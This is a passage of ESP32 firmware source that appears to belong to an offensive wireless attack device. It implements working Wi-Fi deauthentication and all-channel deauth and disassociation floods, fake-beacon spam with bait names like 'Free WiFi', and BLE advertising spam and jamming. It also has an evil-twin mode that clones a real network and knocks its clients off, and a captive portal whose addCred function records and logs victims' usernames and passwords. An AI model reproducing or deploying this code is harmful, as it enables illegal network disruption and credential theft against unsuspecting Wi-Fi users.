  NimBLEAdvertisementData adv;
  if (jammer) buildBleJammerData(adv);
  else buildBleAdvData(type, adv);
  if (!bleAdv->setAdvertisementData(adv)) {
    bleError = "BLE adv data failed";
    return false;
  }
  bleAdv->setMinInterval(0x20);
  bleAdv->setMaxInterval(0x20);
  if (!bleAdv->start()) {
    bleError = "BLE start failed";
    return false;
  }
  bleAdvActive = true;
  return true;
}

static void loopBleSpam() {
  if (!bleActive) return;
  uint32_t now = millis();
  if (bleAdvActive) {
    if ((int32_t)(now - bleBurstEndsAt) >= 0) {
      if (bleAdv) bleAdv->stop();
      bleAdvActive = false;
      bleNextBurstAt = now + 20;
    }
    return;
  }
  if ((int32_t)(now - bleNextBurstAt) < 0) return;
  uint8_t type = blePresetMode;
  if (type == 0) {
    type = (uint8_t)(1 + (bleCycle % 5));
    bleCycle++;
  }
  if (bleStartAdv(false, type)) {
    bleBursts++;
    bleError = "";
    bleBurstEndsAt = now + 130;
  } else {
    if (bleError.length() == 0) bleError = "advertise failed";
    if (!bleStackInited) {
      stopBleSpam();
      return;
    }
    bleNextBurstAt = now + 250;
  }
}

static void startBleSpam(uint8_t preset, int duration) {
  if (currentMode != MODE_IDLE_AP || scanInProgress) return;
  stopBleSpam();
  bleActive = true;
  bleJammerActive = false;
  blePresetMode = preset;
  bleBursts = 0;
  bleCycle = 0;
  bleError = "";
  bleAdvActive = false;
  bleNextBurstAt = millis();
  currentMode = MODE_BLE;
  setAttackEnd(duration);
  Serial.printf("[ble] spam start preset=%s dur=%d\n", blePresetName(preset), duration);
}

static void loopBleJammer() {
  if (!bleJammerActive) return;
  uint32_t now = millis();
  if (bleAdvActive) {
    if ((int32_t)(now - bleBurstEndsAt) >= 0) {
      if (bleAdv) bleAdv->stop();
      bleAdvActive = false;
      bleNextBurstAt = now + 8;
    }
    return;
  }
  if ((int32_t)(now - bleNextBurstAt) < 0) return;
  if (bleStartAdv(true, 0)) {
    jammerBursts++;
    jammerError = "";
    bleError = "";
    bleBurstEndsAt = now + 180;
  } else {
    jammerError = bleError.length() ? bleError : String("BLE jammer failed");
    if (!bleStackInited) {
      stopBleSpam();
      return;
    }
    bleNextBurstAt = now + 250;
  }
}

static void startJammerBle(int duration) {
  if (currentMode != MODE_IDLE_AP || scanInProgress) return;
  stopBleSpam();
  bleJammerActive = true;
  bleActive = false;
  bleError = "";
  jammerError = "";
  bleBursts = 0;
  bleCycle = 0;
  jammerBursts = 0;
  jammerFrames = 0;
  jammerChannel = 0;
  bleAdvActive = false;
  bleNextBurstAt = millis();
  currentMode = MODE_JAMMER_BLE;
  setAttackEnd(duration);
  Serial.printf("[jammer] BLE advertising flood dur=%d\n", duration);
}

// ---------------------------------------------------------------------------
// Deauth / beacon spam loops
// ---------------------------------------------------------------------------
static void runDeauthStep() {
  uint32_t now = millis();
  if (now - lastDeauthAt < 150) return;
  lastDeauthAt = now;

  for (int i = 0; i < 3; i++)
    if (txDeauth(BCAST_MAC, targetBssid, targetBssid, 7)) deauthFrames++;

  uint8_t clients[MAX_DEAUTH_CLIENTS][6];
  int n = collectClientsForBssid(targetBssid, clients, MAX_DEAUTH_CLIENTS);
  deauthClientsSeen = n;
  for (int i = 0; i < n; i++) {
    for (int r = 0; r < 2; r++) {
      if (txDeauth(clients[i], targetBssid, targetBssid, 7)) deauthFrames++;
      if (txDeauth(targetBssid, clients[i], targetBssid, 7)) deauthFrames++;
    }
  }
}

static void sendDeauthForChannel(uint8_t ch) {
  uint8_t apList[24][6];
  uint8_t clList[24][6];
  uint8_t clBssid[24][6];
  int apN = 0, clN = 0;

  portENTER_CRITICAL(&sniffMux);
  uint16_t apCount = seenApCount;
  if (apCount > SEEN_AP_MAX) apCount = SEEN_AP_MAX;
  uint16_t apHead = seenApHead % SEEN_AP_MAX;
  for (uint16_t i = 0; i < apCount && apN < 24; i++) {
    uint16_t pos = (uint16_t)((apHead + SEEN_AP_MAX - 1 - i) % SEEN_AP_MAX);
    const SeenAp &a = seenAps[pos];
    if (a.channel != ch) continue;
    if (a.bssid[0] & 0x01) continue;
    bool dup = false;
    for (int j = 0; j < apN; j++) if (memcmp(apList[j], a.bssid, 6) == 0) { dup = true; break; }
    if (!dup) memcpy(apList[apN++], a.bssid, 6);
  }
  uint16_t clCount = seenClientCount;
  if (clCount > SEEN_CLIENT_MAX) clCount = SEEN_CLIENT_MAX;
  uint16_t clHead = seenClientHead % SEEN_CLIENT_MAX;
  for (uint16_t i = 0; i < clCount && clN < 24; i++) {
    uint16_t pos = (uint16_t)((clHead + SEEN_CLIENT_MAX - 1 - i) % SEEN_CLIENT_MAX);
    const SeenClient &c = seenClients[pos];
    if (c.channel != ch) continue;
    bool dup = false;
    for (int j = 0; j < clN; j++) {
      if (memcmp(clList[j], c.client, 6) == 0 && memcmp(clBssid[j], c.bssid, 6) == 0) { dup = true; break; }
    }
    if (!dup) {
      memcpy(clList[clN], c.client, 6);
      memcpy(clBssid[clN], c.bssid, 6);
      clN++;
    }
  }
  portEXIT_CRITICAL(&sniffMux);

  // Add scan-list APs for this channel as broadcast targets.
  for (int i = 0; i < scanCount && apN < 24; i++) {
    if (scanResults[i].channel != ch) continue;
    bool dup = false;
    for (int j = 0; j < apN; j++) if (memcmp(apList[j], scanResults[i].bssid, 6) == 0) { dup = true; break; }
    if (!dup) memcpy(apList[apN++], scanResults[i].bssid, 6);
  }

  for (int i = 0; i < apN; i++) {
    for (int r = 0; r < 2; r++)
      if (txDeauth(BCAST_MAC, apList[i], apList[i], 7)) deauthFrames++;
  }
  for (int i = 0; i < clN; i++) {
    if (txDeauth(clList[i], clBssid[i], clBssid[i], 7)) deauthFrames++;
    if (txDeauth(clBssid[i], clList[i], clBssid[i], 7)) deauthFrames++;
  }
  if (clN > deauthClientsSeen) deauthClientsSeen = clN;
}

static void runDeauthAllStep() {
  uint32_t now = millis();
  if (now - daPhaseStart < DEAUTH_ALL_DWELL_MS) return;
  sendDeauthForChannel(daChannel);
  daChannel = (uint8_t)((daChannel >= 13) ? 1 : (daChannel + 1));
  esp_wifi_set_channel(daChannel, WIFI_SECOND_CHAN_NONE);
  daPhaseStart = now;
}

static size_t buildBeaconFrame(uint8_t *frame, const uint8_t bssid[6], const uint8_t *ssid, size_t slen, uint8_t ch) {
  if (slen > 32) slen = 32;
  size_t i = 0;
  uint64_t ts = (uint64_t)millis() * 1000ULL;
  frame[i++] = 0x80; frame[i++] = 0x00; frame[i++] = 0x00; frame[i++] = 0x00;
  memset(frame + i, 0xFF, 6); i += 6;
  memcpy(frame + i, bssid, 6); i += 6;
  memcpy(frame + i, bssid, 6); i += 6;
  frame[i++] = 0x00; frame[i++] = 0x00;
  for (int b = 0; b < 8; b++) frame[i++] = (uint8_t)(ts >> (8 * b));
  frame[i++] = 0x64; frame[i++] = 0x00; // beacon interval 100
  frame[i++] = 0x01; frame[i++] = 0x04; // ESS + short preamble
  frame[i++] = 0x00; frame[i++] = (uint8_t)slen;
  if (slen) memcpy(frame + i, ssid, slen);
  i += slen;
  static const uint8_t rates[8] = {0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C};
  frame[i++] = 0x01; frame[i++] = 0x08;
  memcpy(frame + i, rates, 8); i += 8;
  frame[i++] = 0x03; frame[i++] = 0x01; frame[i++] = ch;
  frame[i++] = 0x05; frame[i++] = 0x04;
  frame[i++] = 0x00; frame[i++] = 0x01; frame[i++] = 0x00; frame[i++] = 0x00;
  return i;
}

static size_t makeRandomSsid(uint8_t out[32]) {
  static const char *names[] = {
    "Free WiFi", "FreeWiFi", "Guest", "Guest WiFi", "Hotel Guest",
    "Airport WiFi", "Coffee Shop", "Public WiFi", "Cafe WiFi", "Stay Connected"
  };
  if ((esp_random() & 3) != 0) {
    const char *base = names[esp_random() % (sizeof(names) / sizeof(names[0]))];
    size_t bl = strlen(base);
    char suffix[8];
    snprintf(suffix, sizeof(suffix), "_%04X", (unsigned)(esp_random() & 0xFFFF));
    size_t sl = strlen(suffix);
    memcpy(out, base, bl);
    memcpy(out + bl, suffix, sl);
    return bl + sl;
  }
  static const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
  size_t len = 4 + (esp_random() % 13);
  for (size_t i = 0; i < len; i++) out[i] = (uint8_t)charset[esp_random() % (sizeof(charset) - 1)];
  return len;
}

static void runBeaconStep() {
  uint32_t now = millis();
  if (now - lastBeaconAt < 45) return;
  lastBeaconAt = now;
  uint8_t ch = (uint8_t)(1 + (esp_random() % 13));
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  uint8_t frame[128];
  for (int k = 0; k < 3; k++) {
    uint8_t bssid[6];
    makeRandomBssid(bssid);
    uint8_t ssid[32];
    size_t slen = 0;
    if (!beaconSsids.empty()) {
      const String &s = beaconSsids[esp_random() % beaconSsids.size()];
      slen = s.length();
      if (slen > 32) slen = 32;
      memcpy(ssid, s.c_str(), slen);
    } else {
      slen = makeRandomSsid(ssid);
    }
    if (slen == 0) { ssid[0] = ' '; slen = 1; }
    size_t flen = buildBeaconFrame(frame, bssid, ssid, slen, ch);
    for (int r = 0; r < 2; r++) {
      if (esp_wifi_80211_tx(WIFI_IF_AP, frame, flen, false) == ESP_OK) beaconsSent++;
    }
  }
}

// ---------------------------------------------------------------------------
// Wi-Fi jammer: fixed-channel deauth/disassoc/beacon flood at normal TX power.
// The control AP stays on the jammed channel so the UI can stop it or the
// timer can restore the idle AP.
// ---------------------------------------------------------------------------
static void startJammerWifi(uint8_t ch, int duration) {
  if (ch < 1 || ch > 13) ch = 1;
  enterAttackBase(ch);
  jammerChannel = ch;
  jammerFrames = 0;
  jammerBursts = 0;
  jammerError = "";
  lastJammerAt = 0;
  currentMode = MODE_JAMMER_WIFI;
  setAttackEnd(duration);
  Serial.printf("[jammer] Wi-Fi flood ch=%u dur=%d\n", (unsigned)ch, duration);
}

static void runJammerWifiStep() {
  uint32_t now = millis();
  if (now - lastJammerAt < 6) return;
  lastJammerAt = now;

  uint8_t apList[16][6];
  int apN = 0;
  portENTER_CRITICAL(&sniffMux);
  uint16_t apCount = seenApCount;
  if (apCount > SEEN_AP_MAX) apCount = SEEN_AP_MAX;
  uint16_t apHead = seenApHead % SEEN_AP_MAX;
  for (uint16_t i = 0; i < apCount && apN < 16; i++) {
    uint16_t pos = (uint16_t)((apHead + SEEN_AP_MAX - 1 - i) % SEEN_AP_MAX);
    const SeenAp &a = seenAps[pos];
    if (a.channel != jammerChannel) continue;
    if (a.bssid[0] & 0x01) continue;
    bool dup = false;
    for (int j = 0; j < apN; j++) if (memcmp(apList[j], a.bssid, 6) == 0) { dup = true; break; }
    if (!dup) memcpy(apList[apN++], a.bssid, 6);
  }
  portEXIT_CRITICAL(&sniffMux);
  for (int i = 0; i < scanCount && apN < 16; i++) {
    if (scanResults[i].channel != jammerChannel) continue;
    if (scanResults[i].bssid[0] & 0x01) continue;
    bool dup = false;
    for (int j = 0; j < apN; j++) if (memcmp(apList[j], scanResults[i].bssid, 6) == 0) { dup = true; break; }
    if (!dup) memcpy(apList[apN++], scanResults[i].bssid, 6);
  }

  uint8_t clList[24][6];
  uint8_t clBssid[24][6];
  int clN = 0;
  portENTER_CRITICAL(&sniffMux);
  uint16_t clCount = seenClientCount;
  if (clCount > SEEN_CLIENT_MAX) clCount = SEEN_CLIENT_MAX;
  uint16_t clHead = seenClientHead % SEEN_CLIENT_MAX;
  for (uint16_t i = 0; i < clCount && clN < 24; i++) {
    uint16_t pos = (uint16_t)((clHead + SEEN_CLIENT_MAX - 1 - i) % SEEN_CLIENT_MAX);
    const SeenClient &c = seenClients[pos];
    if (c.channel != jammerChannel) continue;
    bool dup = false;
    for (int j = 0; j < clN; j++) {
      if (memcmp(clList[j], c.client, 6) == 0 && memcmp(clBssid[j], c.bssid, 6) == 0) {
        dup = true;
        break;
      }
    }
    if (!dup) {
      memcpy(clList[clN], c.client, 6);
      memcpy(clBssid[clN], c.bssid, 6);
      clN++;
    }
  }
  portEXIT_CRITICAL(&sniffMux);

  for (int i = 0; i < apN; i++) {
    if (txDeauth(BCAST_MAC, apList[i], apList[i], 7)) jammerFrames++;
    if (txDisassoc(BCAST_MAC, apList[i], apList[i], 8)) jammerFrames++;
  }
  for (int i = 0; i < clN; i++) {
    if (txDeauth(clList[i], clBssid[i], clBssid[i], 7)) jammerFrames++;
    if (txDeauth(clBssid[i], clList[i], clBssid[i], 7)) jammerFrames++;
    if (txDisassoc(clList[i], clBssid[i], clBssid[i], 8)) jammerFrames++;
    if (txDisassoc(clBssid[i], clList[i], clBssid[i], 8)) jammerFrames++;
  }

  uint8_t frame[128];
  for (int k = 0; k < 3; k++) {
    uint8_t bssid[6];
    makeRandomBssid(bssid);
    uint8_t ssid[32];
    size_t slen = makeRandomSsid(ssid);
    size_t flen = buildBeaconFrame(frame, bssid, ssid, slen, jammerChannel);
    if (esp_wifi_80211_tx(WIFI_IF_AP, frame, flen, false) == ESP_OK) jammerFrames++;
  }
}

// ---------------------------------------------------------------------------
// Portal / evil twin
// ---------------------------------------------------------------------------
static void addCred(const String &u, const String &p) {
  if (credCount >= MAX_CREDS) {
    for (int i = 1; i < MAX_CREDS; i++) creds[i - 1] = creds[i];
    credCount = MAX_CREDS - 1;
  }
  Cred &c = creds[credCount++];
  uint32_t s = millis() / 1000UL;
  char buf[24];
  snprintf(buf, sizeof(buf), "%luh:%02lum:%02lus",
           (unsigned long)(s / 3600), (unsigned long)((s % 3600) / 60), (unsigned long)(s % 60));
  c.time = String(buf);
  c.ssid = portalSsid;
  c.user = u;
  c.pass = p;
  c.ip = server.client().remoteIP().toString();
  Serial.printf("[portal] captured user='%s' pass='%s' ip=%s\n", u.c_str(), p.c_str(), c.ip.c_str());
}

static void execPortal(const String &ssidIn, int ch, int duration) {
  stopBleSpam();
  esp_wifi_set_promiscuous(false);
  dnsServer.stop();
  String ssid = ssidIn.length() ? ssidIn : String("Free WiFi");
  if (ssid.length() > 32) ssid = ssid.substring(0, 32);
  if (ch < 1 || ch > 13) ch = 1;
  portalSsid = ssid;
  evilDeauthEnabled = false;
  memset(evilBssid, 0, sizeof(evilBssid));
  WiFi.setSleep(false);
  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid.c_str(), nullptr, ch, 0, 8, false, WIFI_AUTH_OPEN);
  currentApSecured = false;
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  WiFi.softAPConfig(AP_IP, AP_IP, AP_MASK);
  applyMaxTxPower();
  delay(30);
  dnsServer.start(53, "*", WiFi.softAPIP());
  currentMode = MODE_PORTAL;
  setAttackEnd(duration);
  Serial.printf("[portal] open AP '%s' ch=%d dur=%d ip=%s\n",
                ssid.c_str(), ch, duration, WiFi.softAPIP().toString().c_str());
}

static void execEvil(int idx, int duration, bool deauth, const String &manualSsid, int manualCh) {
  String ssid;
  uint8_t ch = 1;
  uint8_t bssid[6];
  memset(bssid, 0, sizeof(bssid));
  if (idx >= 0 && idx < scanCount) {
    ssid = scanResults[idx].ssid;
    ch = scanResults[idx].channel;
    memcpy(bssid, scanResults[idx].bssid, 6);
  } else {
    ssid = manualSsid;
    if (manualCh >= 1 && manualCh <= 13) ch = (uint8_t)manualCh;
  }
  if (ssid.length() == 0) ssid = "(hidden)";
  if (ssid.length() > 32) ssid = ssid.substring(0, 32);
  if (ch < 1 || ch > 13) ch = 1;

  stopBleSpam();
  esp_wifi_set_promiscuous(false);
  dnsServer.stop();
  portalSsid = ssid;
  memcpy(evilBssid, bssid, 6);
  bool validBssid = (bssid[0] | bssid[1] | bssid[2] | bssid[3] | bssid[4] | bssid[5]) != 0;
  evilDeauthEnabled = deauth && validBssid;
  evilDeauthFrames = 0;
  lastEvilDeauthAt = 0;
  deauthClientsSeen = 0;

  WiFi.setSleep(false);
  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid.c_str(), nullptr, ch, 0, 8, false, WIFI_AUTH_OPEN);
  currentApSecured = false;
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  WiFi.softAPConfig(AP_IP, AP_IP, AP_MASK);
  applyMaxTxPower();
  delay(30);

  if (evilDeauthEnabled) {
    portENTER_CRITICAL(&sniffMux);
    seenApHead = 0; seenApCount = 0;
    seenClientHead = 0; seenClientCount = 0;
    portEXIT_CRITICAL(&sniffMux);
    wifi_promiscuous_filter_t filter = {};
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(snifferCb);
    esp_wifi_set_promiscuous(true);
  }
  dnsServer.start(53, "*", WiFi.softAPIP());
  currentMode = MODE_EVIL;
  setAttackEnd(duration);
  Serial.printf("[evil] clone '%s' ch=%d deauth=%d dur=%d ip=%s\n",
                ssid.c_str(), ch, evilDeauthEnabled ? 1 : 0, duration,
                WiFi.softAPIP().toString().c_str());
}

static void runEvilDeauthStep() {
  if (!evilDeauthEnabled) return;
  uint32_t now = millis();
  if (now - lastEvilDeauthAt < 250) return;
  lastEvilDeauthAt = now;

  for (int i = 0; i < 3; i++)
    if (txDeauth(BCAST_MAC, evilBssid, evilBssid, 7)) evilDeauthFrames++;

  uint8_t clients[MAX_DEAUTH_CLIENTS][6];
  int n = collectClientsForBssid(evilBssid, clients, MAX_DEAUTH_CLIENTS);
  deauthClientsSeen = n;
  for (int i = 0; i < n; i++) {
    for (int r = 0; r < 2; r++) {
      if (txDeauth(clients[i], evilBssid, evilBssid, 7)) evilDeauthFrames++;
      if (txDeauth(evilBssid, clients[i], evilBssid, 7)) evilDeauthFrames++;
    }
  }
}

// ---------------------------------------------------------------------------
// Scan + STA link
// ---------------------------------------------------------------------------
static void runScan() {
  if (currentMode != MODE_IDLE_AP || bleActive) {
    scanInProgress = false;
    return;
  }
  scanInProgress = true;
  scanDone = false;
  bool linked = (WiFi.status() == WL_CONNECTED);
  WiFi.scanDelete();
  int n = WiFi.scanNetworks(false, true, false, 120);
  scanCount = 0;
  if (n > 0) {
    int lim = (n < MAX_SCAN) ? n : MAX_SCAN;
    for (int i = 0; i < lim; i++) {
      ApInfo &ap = scanResults[scanCount];
      ap.ssid = WiFi.SSID(i);
      const uint8_t *b = WiFi.BSSID(i);
      if (b) memcpy(ap.bssid, b, 6); else memset(ap.bssid, 0, 6);
      ap.rssi = (int8_t)WiFi.RSSI(i);
      ap.channel = (uint8_t)WiFi.channel(i);
      ap.enc = (uint8_t)WiFi.encryptionType(i);
      scanCount++;
    }
  }
  WiFi.scanDelete();
  if (!linked) {
    startControlAP(AP_CHANNEL_DEF);
  }
  scanInProgress = false;
  scanDone = true;
  Serial.printf("[scan] %d networks (stored %d)\n", n, scanCount);
}

static void execWifiLink(const String &ssid, const String &pass) {
  stopBleSpam();
  dnsServer.stop();
  esp_wifi_set_promiscuous(false);
  startControlAP(AP_CHANNEL_DEF);
  currentMode = MODE_IDLE_AP;
  attackEndsAt = 0;
  WiFi.mode(WIFI_AP_STA);
  applyMaxTxPower();
  WiFi.setSleep(false);
  staTargetSsid = ssid;
  staConnecting = true;
  staConnectStart = millis();
  if (pass.length()) WiFi.begin(ssid.c_str(), pass.c_str());
  else WiFi.begin(ssid.c_str());
  Serial.printf("[wifi] linking to '%s'\n", ssid.c_str());
}

static void execUnlink() {
  WiFi.disconnect(false);
  delay(20);
  startIdleAP();
  Serial.println(F("[wifi] unlinked, AP restored"));
}

// ---------------------------------------------------------------------------
// Wi-Fi repeater (AP + STA with NAPT): clients of the local AP share the
// upstream STA connection through NAT, with DHCP and DNS served locally.
// ---------------------------------------------------------------------------
static void enableRepeaterNapt() {
  // WiFi.AP.enableNAPT() requires the AP netif started bit (set from the
  // WIFI_EVENT_AP_START event). Retry later if the event has not arrived yet.
  if (!WiFi.AP.started()) return;

  IPAddress dns = WiFi.dnsIP();
  bool haveDns = (dns != IPAddress(0, 0, 0, 0));
  bool dnsOk = true;
  if (haveDns && dns != repeaterDhcpDns) {
    if (setApDhcpDns(true, dns)) {
      repeaterDhcpDns = dns;
      Serial.printf("[repeater] DHCP DNS set to %s\n", repeaterDhcpDns.toString().c_str());
    } else {
      dnsOk = false;
      Serial.printf("[repeater] keeping DHCP DNS %s (failed to set %s)\n",
                    repeaterDhcpDns.toString().c_str(), dns.toString().c_str());
    }
  }
  if (!repeaterNapt) {
    if (WiFi.AP.enableNAPT(true)) {
      repeaterNapt = true;
      Serial.printf("[repeater] upstream online, NAPT enabled, dhcp dns=%s\n",
                    repeaterDhcpDns.toString().c_str());
    } else {
      repeaterError = "NAT enable failed";
      Serial.println(F("[repeater] failed to enable NAPT"));
      return;
    }
  }
  if (!dnsOk) {
    repeaterError = "DHCP DNS update failed";
  } else if (!haveDns) {
    repeaterError = "Waiting for upstream DNS";
  } else {
    repeaterError = "";
  }
}

static bool execRepeater(const String &upSsid, const String &upPass, const String &apSsidIn,
                         const String &apPassIn, const String &bssidIn) {
  stopBleSpam();
  dnsServer.stop();
  esp_wifi_set_promiscuous(false);
  disableNapt();
  portalSsid = "";
  evilDeauthEnabled = false;
  staConnecting = false;

  String apSsid = apSsidIn.length() ? apSsidIn : upSsid;
  if (apSsid.length() > 32) apSsid = apSsid.substring(0, 32);
  // When inheriting the upstream password keep a 64-hex-digit raw PSK intact
  // so the local AP uses the exact same key as the upstream network.
  String apPass = apPassIn.length() ? apPassIn : upPass;
  wifi_auth_mode_t auth = (apPass.length() >= 8) ? WIFI_AUTH_WPA2_PSK : WIFI_AUTH_OPEN;
  const char *apPassPtr = (auth == WIFI_AUTH_OPEN) ? nullptr : apPass.c_str();

  // Pin the scanned BSSID of the upstream network. This prevents the STA from
  // associating with the local softAP when the local AP reuses the upstream
  // SSID/password. The STA scans all channels (channel 0) so it still finds the
  // network if the cached channel is stale; the local AP starts on the scanned
  // channel when known.
  uint8_t upBssid[6] = {0};
  bool hasBssid = parseMac(bssidIn, upBssid);
  uint8_t apCh = 1;
  if (hasBssid) {
    for (int i = 0; i < scanCount; i++) {
      if (memcmp(scanResults[i].bssid, upBssid, 6) == 0) {
        if (scanResults[i].channel >= 1 && scanResults[i].channel <= 13) {
          apCh = scanResults[i].channel;
        }
        break;
      }
    }
  } else {
    // No explicit BSSID: pin the strongest scanned AP with this SSID.
    int bestRssi = -1000;
    for (int i = 0; i < scanCount; i++) {
      if ((scanResults[i].bssid[0] & 0x01) == 0 &&
          scanResults[i].ssid == upSsid && scanResults[i].rssi > bestRssi) {
        memcpy(upBssid, scanResults[i].bssid, 6);
        hasBssid = true;
        bestRssi = scanResults[i].rssi;
        if (scanResults[i].channel >= 1 && scanResults[i].channel <= 13) {
          apCh = scanResults[i].channel;
        }
      }
    }
  }
  if (!hasBssid) {
    Serial.println(F("[repeater] upstream BSSID unknown, restoring idle AP"));
    startIdleAP();
    return false;
  }

  WiFi.setSleep(false);
  if (WiFi.getMode() & WIFI_MODE_STA) {
    WiFi.disconnect(false, false);
    delay(20);
  }
  WiFi.mode(WIFI_AP);
  delay(50);
  bool apOk = WiFi.softAPConfig(AP_IP, AP_IP, AP_MASK, AP_DHCP_START, REPEATER_DEFAULT_DNS);
  if (apOk) {
    apOk = WiFi.softAP(apSsid.c_str(), apPassPtr, apCh, 0, 8, false, auth);
  }
  if (apOk) {
    currentApSecured = (auth != WIFI_AUTH_OPEN);
    esp_wifi_set_channel(apCh, WIFI_SECOND_CHAN_NONE);
  }
  if (!apOk) {
    Serial.println(F("[repeater] local AP start failed, restoring idle AP"));
    startIdleAP();
    return false;
  }
  WiFi.mode(WIFI_AP_STA);
  applyMaxTxPower();

  repeaterUpSsid = upSsid;
  repeaterApSsid = apSsid;
  repeaterDhcpDns = REPEATER_DEFAULT_DNS;
  repeaterNapt = false;
  repeaterError = "";
  repeaterNextNaptTry = 0;

  currentMode = MODE_REPEATER;
  attackEndsAt = 0;
  staTargetSsid = upSsid;
  staConnecting = true;
  staConnectStart = millis();

  const char *upPassPtr = upPass.length() ? upPass.c_str() : nullptr;
  wl_status_t beginStatus = WiFi.begin(upSsid.c_str(), upPassPtr, 0, upBssid, true);
  if (beginStatus == WL_CONNECT_FAILED) {
    repeaterError = "Failed to start upstream connection";
  }

  char macStr[18] = "auto";
  macToStr(upBssid, macStr);
  Serial.printf("[repeater] AP '%s' ch=%d auth=%s -> upstream '%s' bssid=%s\n",
                apSsid.c_str(), apCh, auth == WIFI_AUTH_OPEN ? "OPEN" : "WPA2",
                upSsid.c_str(), macStr);
  return true;
}

static void loopRepeater() {
  if (currentMode != MODE_REPEATER) return;
  wl_status_t status = WiFi.status();
  uint32_t now = millis();
  if (status == WL_CONNECTED) {
    staConnecting = false;
    IPAddress upDns = WiFi.dnsIP();
    bool dnsKnown = (upDns != IPAddress(0, 0, 0, 0));
    bool dnsStale = dnsKnown && (upDns != repeaterDhcpDns);
    if (!repeaterNapt || dnsStale) {
      if ((int32_t)(now - repeaterNextNaptTry) >= 0) {
        repeaterNextNaptTry = now + 3000;
        enableRepeaterNapt();
      }
    } else if (dnsKnown && repeaterError.length() > 0) {
      repeaterError = "";
    }
    return;
  }
  disableNapt();
  if (!staConnecting) {
    // Upstream link just dropped; restart the retry timer from now.
    staConnecting = true;
    staConnectStart = now;
  }
  if (status == WL_NO_SSID_AVAIL) {
    repeaterError = "Upstream SSID not found";
  } else if (status == WL_CONNECT_FAILED) {
    repeaterError = "Upstream connect failed (check password)";
  } else if (status == WL_CONNECTION_LOST) {
    repeaterError = "Upstream connection lost";
  } else if (repeaterError.length() == 0) {
    repeaterError = "Connecting to upstream...";
  }
  if (now - staConnectStart > 15000UL) {
    staConnectStart = now;
    repeaterError = "Retrying upstream connection...";
    Serial.printf("[repeater] retrying upstream '%s'\n", repeaterUpSsid.c_str());
    WiFi.reconnect();
  }
}

static void loopSta() {
  if (currentMode == MODE_REPEATER) return;
  if (!staConnecting) return;
  if (WiFi.status() == WL_CONNECTED) {
    staConnecting = false;
    Serial.printf("[wifi] linked to '%s' ip=%s\n", WiFi.SSID().c_str(), WiFi.localIP().toString().c_str());
    return;
  }
  if (millis() - staConnectStart > 15000UL) {
    staConnecting = false;
    WiFi.disconnect(false);
    WiFi.mode(WIFI_AP);
    startIdleAP();
    Serial.println(F("[wifi] link timeout, AP restored"));
  }
}

// ---------------------------------------------------------------------------
// Pending action execution
// ---------------------------------------------------------------------------
static bool pendingBusy() {
  return pending.type != ACT_NONE;
}

static void scheduleAction(PendingType t, uint32_t delayMs) {
  pending.type = t;
  pending.due = millis() + delayMs;
}

static void executePending() {
  if (pending.type == ACT_NONE) return;
  if ((int32_t)(millis() - pending.due) < 0) return;
  PendingAction p = pending;
  pending.type = ACT_NONE;

  switch (p.type) {
    case ACT_SCAN:
      runScan();
      break;
    case ACT_DEAUTH: {
      if (p.a < 0 || p.a >= scanCount) break;
      if (currentMode != MODE_IDLE_AP || bleActive) break;
      ApInfo target = scanResults[p.a];
      memcpy(targetBssid, target.bssid, 6);
      targetChannel = target.channel ? target.channel : 1;
      enterAttackBase(targetChannel);
      deauthFrames = 0;
      deauthClientsSeen = 0;
      lastDeauthAt = 0;
      currentMode = MODE_DEAUTH;
      setAttackEnd(p.b);
      Serial.printf("[deauth] target %s ch=%d dur=%d\n", target.ssid.c_str(), targetChannel, p.b);
      break;
    }
    case ACT_DEAUTH_ALL:
      if (currentMode != MODE_IDLE_AP || bleActive) break;
      enterAttackBase(1);
      deauthFrames = 0;
      deauthClientsSeen = 0;
      daChannel = 1;
      daPhaseStart = millis();
      currentMode = MODE_DEAUTH_ALL;
      setAttackEnd(p.b);
      Serial.printf("[deauth-all] dur=%d\n", p.b);
      break;
    case ACT_BEACON:
      if (currentMode != MODE_IDLE_AP || bleActive) break;
      beaconSsids.clear();
      {
        int start = 0;
        while (start < (int)p.s1.length() && beaconSsids.size() < 24) {
          int nl = p.s1.indexOf('\n', start);
          String line = (nl < 0) ? p.s1.substring(start) : p.s1.substring(start, nl);
          line.trim();
          if (line.length()) {
            if (line.length() > 32) line = line.substring(0, 32);
            beaconSsids.push_back(line);
          }
          if (nl < 0) break;
          start = nl + 1;
        }
      }
      enterAttackBase(1);
      beaconsSent = 0;
      lastBeaconAt = 0;
      currentMode = MODE_BEACON;
      setAttackEnd(p.b);
      Serial.printf("[beacon] start custom=%u dur=%d\n", (unsigned)beaconSsids.size(), p.b);
      break;
    case ACT_BLE:
      startBleSpam((uint8_t)p.a, p.b);
      break;
    case ACT_PORTAL:
      if (currentMode != MODE_IDLE_AP || bleActive) break;
      execPortal(p.s1, p.a, p.b);
      break;
    case ACT_EVIL:
      if (currentMode != MODE_IDLE_AP || bleActive) break;
      execEvil(p.a, p.b, p.c != 0, p.s1, p.d);
      break;
    case ACT_STOP:
      startIdleAP();
      Serial.println(F("[mode] stop -> idle AP"));
      break;
    case ACT_WIFI:
      execWifiLink(p.s1, p.s2);
      break;
    case ACT_UNLINK:
      execUnlink();
      break;
    case ACT_REBOOT:
      ESP.restart();
      break;
    case ACT_REPEATER:
      if (currentMode != MODE_IDLE_AP || bleActive || scanInProgress) break;
      if (execRepeater(p.s1, p.s2, p.s3, p.s4, p.s5)) setAttackEnd(p.b);
      break;
    case ACT_JAMMER:
      if (currentMode != MODE_IDLE_AP || bleActive || scanInProgress) break;
      if (p.a == JAMMER_KIND_WIFI) startJammerWifi((uint8_t)p.c, p.b);
      else if (p.a == JAMMER_KIND_BLE) startJammerBle(p.b);
      break;
    default:
      break;
  }
}

static void checkTimedExpiry() {
  if (attackEndsAt == 0) return;
  if (currentMode == MODE_IDLE_AP) { attackEndsAt = 0; return; }
  if ((int32_t)(millis() - attackEndsAt) < 0) return;
